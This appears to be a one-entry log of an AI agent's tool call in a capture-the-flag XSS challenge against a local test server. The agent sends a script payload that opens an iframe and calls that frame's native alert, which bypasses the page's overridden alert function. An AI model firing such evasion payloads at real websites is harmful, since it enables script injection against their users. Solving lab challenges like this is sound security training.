# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用干净 iframe 窗口的原生 alert 触发，绕过主窗口 alert 被覆写的问题","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"query":{"name":"\u003cscript\u003evar f=document.createElement('iframe');document.body.appendChild(f);f.contentWindow.alert('XSS')\u003c/script\u003e"},"regexp-match":"solution-text|Fail|Congrat|flag|XSS","url":"http://127.0.0.1:32848/page"},"identifier":"xss_iframe_alert"}
```

